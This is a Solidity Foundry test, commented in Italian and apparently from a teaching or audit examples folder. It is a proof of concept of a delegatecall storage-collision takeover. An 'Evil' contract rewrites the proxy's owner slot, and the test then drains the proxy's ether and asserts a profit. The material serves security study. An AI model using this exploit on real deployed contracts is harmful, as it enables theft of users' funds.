// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

// PoC di riferimento: delegatecall a destinazione arbitraria + collisione storage.
// Esegui: forge test --match-path "examples/poc/DelegatecallCollision_PoC.t.sol" -vvv

import "forge-std/Test.sol";
import {DelegateProxy} from "../vulnerable/DelegateProxy.sol";

/// Contratto malevolo con lo STESSO layout del proxy: owner nello slot 0.
contract Evil {
    address public owner; // slot 0 — collide con DelegateProxy.owner
    function pwn(address newOwner) external {
        owner = newOwner; // scrive sullo slot 0 dello storage del CHIAMANTE (il proxy)
    }
}

contract DelegatecallCollisionPoC is Test {
    DelegateProxy proxy;
    Evil evil;
    address attacker = makeAddr("attacker");

    function setUp() public {
        proxy = new DelegateProxy();              // owner = address(this)
        evil = new Evil();
        vm.deal(address(proxy), 5 ether);         // fondi da rubare
    }

    function test_exploit() public {
        uint256 before = attacker.balance;

        vm.startPrank(attacker);
        // delegatecall su Evil.pwn: esegue sullo storage del proxy -> owner = attacker
        proxy.execute(address(evil), abi.encodeWithSignature("pwn(address)", attacker));
        assertEq(proxy.owner(), attacker, "takeover dell'owner fallito");
        proxy.withdraw();                         // ora l'attaccante è owner
        vm.stopPrank();

        // INVARIANTE DI PROFITTO
        assertGt(attacker.balance, before, "nessun profitto");
        assertEq(address(proxy).balance, 0, "proxy non svuotato");
    }
}
